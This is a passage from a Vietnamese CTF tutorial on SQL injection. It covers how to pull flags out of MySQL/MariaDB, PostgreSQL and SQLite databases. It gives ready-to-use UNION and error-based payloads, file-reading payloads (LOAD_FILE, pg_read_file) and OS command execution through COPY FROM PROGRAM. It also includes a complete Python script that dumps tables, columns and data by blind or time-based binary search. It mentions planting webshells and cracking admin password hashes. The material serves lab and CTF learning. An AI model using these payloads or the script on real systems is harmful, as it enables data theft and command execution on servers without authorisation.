Kết quả lẫn vài cột hệ thống tên `FLAG`, `FLAGS` trong `information_schema` và `performance_schema` (vì `LIKE` không phân biệt hoa thường), cứ bỏ qua chúng.

### Bước 2: đọc bảng chứa flag

Bảng ở database hay schema khác thì ghi tên đầy đủ, có dấu chấm ở giữa:

```text
x' UNION SELECT GROUP_CONCAT(gia_tri),2 FROM secret.flag_9f2c-- -          MySQL: database.bảng
x' UNION SELECT string_agg(flag,','),NULL FROM bi_mat.flags-- -            PostgreSQL: schema.bảng
x' UNION SELECT group_concat(flag),NULL FROM flags-- -                     SQLite
```

**PostgreSQL có lối tắt không cần biết tên cột.** `query_to_xml` chạy một câu truy vấn bất kỳ rồi trả về kết quả dạng XML, gói gọn trong một giá trị:

```text
x' UNION SELECT query_to_xml('select * from bi_mat.flags',true,true,'')::text,NULL-- -
x' UNION SELECT schema_to_xml('bi_mat',true,true,'')::text,NULL-- -
```

Dòng đầu đổ cả một bảng, dòng sau đổ cả một schema. Còn `database_to_xml(true,true,'')` đổ toàn bộ cơ sở dữ liệu: trên lab chỉ ra 427 ký tự, nhưng cơ sở dữ liệu thật có thể nặng hàng MB, nên chỉ dùng khi biết nó nhỏ.

### Khi trang chỉ in thông báo lỗi

| Hệ quản trị | Payload | Kết quả thử |
|---|---|---|
| MariaDB | `x' AND extractvalue(1,concat(0x7e,(SELECT SUBSTRING(gia_tri,1,30) FROM secret.flag_9f2c)))-- -` | `XPATH syntax error: '~FLAG{p2h_mysql_db_khac_rat_dai'`. Đổi `1,30` thành `31,30` để lấy đoạn sau, đoạn trả về chỉ còn `~` là đã hết |
| PostgreSQL | `x' AND 1=CAST((SELECT string_agg(flag,',') FROM bi_mat.flags) AS int)-- -` | `invalid input syntax for type integer: "FLAG{...}"` |
| PostgreSQL, cả bảng trong một lỗi | `x' AND 1=CAST((SELECT query_to_xml('select * from bi_mat.flags',true,true,'')::text) AS int)-- -` | Nguyên bảng dạng XML nằm trong thông báo lỗi |
| SQLite | `Ao thun' AND json_extract('{}',(SELECT flag FROM flags))-- -` | `bad JSON path: 'FLAG{...}'` |

Không lấy đoạn thì flag 58 ký tự trên lab chỉ hiện `~FLAG{p2h_mysql_db_khac_rat_d...`, vì MariaDB cắt thông báo lỗi này còn 32 ký tự. Rất dễ tưởng nhầm đó là flag.

Ở dòng PostgreSQL thứ hai, cặp `(SELECT ...)` bọc quanh `query_to_xml` là bắt buộc. Thiếu nó, trang không báo lỗi gì khi dùng `x'` (đã thử): PostgreSQL chỉ gọi hàm khi có dòng khớp điều kiện, mà không sản phẩm nào tên `x`. Bọc trong `(SELECT ...)` thì phần đó được tính một lần trước khi quét bảng. SQLite cũng chỉ tính vế sau `AND` khi có dòng khớp, nhưng bọc thêm `(SELECT ...)` vẫn không báo lỗi (đã thử), nên dòng SQLite dùng `Ao thun`, một tên sản phẩm có thật.

### Khi trang không in gì: đọc tệp và chạy lệnh

| Hệ quản trị | Payload | Kết quả thử |
|---|---|---|
| MariaDB | `x' UNION SELECT LOAD_FILE('/flag.txt'),2-- -` | Ra flag, nhưng là tệp của **máy chạy cơ sở dữ liệu** (xem bên dưới) |
| PostgreSQL | `x' UNION SELECT pg_read_file('/flag.txt'),NULL-- -` | Ra flag. Cần quyền superuser, kiểm tra bằng `SELECT rolsuper FROM pg_roles WHERE rolname=current_user` |

**`LOAD_FILE` và `pg_read_file` đọc tệp trên máy cơ sở dữ liệu, không phải máy web.** Trong Docker, hai thứ này thường là hai container khác nhau. Khi thử, `LOAD_FILE('/flag.txt')` trả về flag cất trong container MariaDB, khác hẳn flag cất trong container web. Đề bài nói flag ở "server" mà đọc ra thứ lạ, hãy nhớ điều này.

PostgreSQL cho chạy lệnh hệ điều hành bằng `COPY ... FROM PROGRAM`, cần stacked queries (psycopg2 cho phép) và quyền superuser. Ba request lần lượt: tạo bảng chứa kết quả, đọc bảng, rồi dọn dẹp:

```text
x'; CREATE TABLE p2h_kq(t text); COPY p2h_kq FROM PROGRAM 'cat /flag.txt; id';-- -
x' UNION SELECT string_agg(t,' | '),NULL FROM p2h_kq-- -
x'; DROP TABLE p2h_kq;-- -
```

Kết quả thử: `FLAG{p2h_pg_tep} | uid=70(postgres) gid=70(postgres) groups=70(postgres)`. Lệnh chạy trên máy cơ sở dữ liệu bằng user `postgres`. Đừng tìm cách nhét `COPY` vào `query_to_xml` để khỏi cần stacked queries: PostgreSQL từ chối với lỗi `COPY is not allowed in a non-volatile function` (đã thử).

### Khi chỉ có đúng/sai hoặc thời gian: script dò trọn gói

Script dưới đây làm đủ ba bước theo kiểu hỏi đáp: liệt kê bảng (ngoài phần hệ thống), bạn chọn bảng, liệt kê cột, bạn chọn cột, rồi đọc dữ liệu. Mỗi ký tự tốn khoảng 7 request nhờ tìm kiếm nhị phân.

```python
import sys
import time
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://target/search"
HE = sys.argv[2] if len(sys.argv) > 2 else "mysql"          # mysql, pg hoặc sqlite
CHE_DO = sys.argv[3] if len(sys.argv) > 3 else "dung-sai"   # hoặc thoi-gian (mysql, pg)
s = requests.Session()

CHO = {                                     # bắt cơ sở dữ liệu chờ 1 giây khi điều kiện đúng
    "mysql": "(SELECT 1 FROM (SELECT IF(({d}),SLEEP(1),0))a)",
    "pg": "(SELECT CASE WHEN ({d}) THEN pg_sleep(1) ELSE pg_sleep(0) END) IS NOT NULL",
}


def dung(dieu_kien):
    """Gửi một request, trả về True nếu điều kiện SQL đúng."""
    if CHE_DO == "thoi-gian":
        bat_dau = time.time()
        s.get(URL, params={"q": "Ao thun' AND " + CHO[HE].format(d=dieu_kien) + "-- -"}, timeout=15)
        return time.time() - bat_dau > 0.9
    r = s.get(URL, params={"q": f"Ao thun' AND ({dieu_kien})-- -"}, timeout=10)
    time.sleep(0.2)                             # giữ nhịp vừa phải
    return "Con hang" in r.text                 # chữ chỉ hiện khi điều kiện đúng, sửa theo bài


DO = {
    "mysql": {
        "bang": "SELECT GROUP_CONCAT(table_schema,'.',table_name) FROM information_schema.tables"
                " WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys')",
        "cot": "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns"
               " WHERE CONCAT(table_schema,'.',table_name)='{bang}'",
        "du_lieu": "SELECT GROUP_CONCAT({cot}) FROM {bang}",
        "ky_tu": "ASCII(SUBSTRING(({q}),{i},1))",
    },
    "pg": {
        "bang": "SELECT string_agg(table_schema||'.'||table_name,',') FROM information_schema.tables"
                " WHERE table_schema NOT IN ('pg_catalog','information_schema')",
        "cot": "SELECT string_agg(column_name,',') FROM information_schema.columns"
               " WHERE table_schema||'.'||table_name='{bang}'",
        "du_lieu": "SELECT string_agg({cot}::text,',') FROM {bang}",
        "ky_tu": "ASCII(SUBSTRING(({q}),{i},1))",
    },
    "sqlite": {
        "bang": "SELECT group_concat(name) FROM sqlite_master WHERE type='table'",
        "cot": "SELECT group_concat(name) FROM pragma_table_info('{bang}')",
        "du_lieu": "SELECT group_concat({cot}) FROM {bang}",
        "ky_tu": "unicode(substr(({q}),{i},1))",
    },
}[HE]


def lay(truy_van, toi_da=300):
    """Đọc từng ký tự kết quả của một câu SELECT bằng tìm kiếm nhị phân."""
    ket_qua = ""
    for i in range(1, toi_da + 1):
        thap, cao = 0, 127
        while thap < cao:
            giua = (thap + cao) // 2
            if dung(f"{DO['ky_tu'].format(q=truy_van, i=i)}>{giua}"):
                thap = giua + 1
            else:
                cao = giua
        if thap == 0:                           # hết chuỗi
            break
        ket_qua += chr(thap)
        print("\r" + ket_qua, end="", flush=True)
    print()
    return ket_qua


print("Các bảng:", lay(DO["bang"]))
bang = input("Chọn bảng: ").strip()
print("Các cột:", lay(DO["cot"].format(bang=bang)))
cot = input("Chọn cột: ").strip()
print("Dữ liệu:", lay(DO["du_lieu"].format(bang=bang, cot=cot)))
```

Chạy: `python sqli_do.py http://target/search mysql dung-sai`. Trước khi chạy, sửa cho đúng bài: tên tham số `q`, giá trị có thật `Ao thun` (dùng giá trị có thật để vế `AND` luôn được tính), và dòng chữ chỉ hiện khi điều kiện đúng.

Kết quả thử ở chế độ `dung-sai`: cả ba hệ đều ra flag. Với MariaDB, script tự tìm ra database `secret` mà trang web không hề nhắc tới, rồi đọc trọn flag 58 ký tự.

Chế độ `thoi-gian` dành cho trang không đổi gì cả: mỗi điều kiện đúng làm trang chậm 1 giây. Trọn ba bước mất 7 phút 37 giây với MariaDB (bảng `secret.flag_9f2c,shop.products,shop.users`, cột `gia_tri`, rồi flag 58 ký tự) và 5 phút 5 giây với PostgreSQL. Chậm, nhưng chạy một lần là xong. SQLite không có hàm `sleep` nên script không có chế độ thời gian cho nó.

Trang chậm sẵn hoặc mạng chập chờn thì đổi `SLEEP(1)`, `pg_sleep(1)` thành 2 giây và ngưỡng `0.9` thành `1.9`, để một request chậm tình cờ không bị hiểu nhầm là "đúng".

### Flag không nằm trong cơ sở dữ liệu

- **Flag ở trang chỉ admin xem được:** lấy mật khẩu admin rồi đăng nhập. Mật khẩu dạng băm thì bẻ offline, hoặc dùng UNION để [vượt trang đăng nhập](#vượt-trang-đăng-nhập) bằng một mật khẩu băm do bạn chọn.
- **Flag nằm trong tệp của máy web:** SQL injection không với tới được. Tìm lỗ hổng khác trên trang (đọc tệp, chạy lệnh), hoặc ghi webshell nếu cơ sở dữ liệu và web chạy chung máy, xem [Đọc, ghi tệp và chạy lệnh](#đọc-ghi-tệp-và-chạy-lệnh).
- Xem thêm cách dò theo từng tình huống ở [Tìm và lấy flag](../00-Phuong-Phap/09-Tim-Va-Lay-Flag.md).

## Luyện tập

- [PortSwigger Web Security Academy: SQL injection](https://portswigger.net/web-security/sql-injection) (18 lab, từ cơ bản đến blind, có lab vượt WAF bằng mã hoá XML).
- picoCTF: các bài dạng "SQLiLite", "More SQLi", "SQL Direct" trong picoGym.
- Root-Me: nhóm bài SQL injection (Authentication, String, Numeric, Error, Blind, Time based, Filter bypass, Insert...).

## Tham khảo

- [PayloadsAllTheThings: SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [PortSwigger: SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [HackTricks: SQL Injection](https://hacktricks.wiki/en/pentesting-web/sql-injection/index.html)
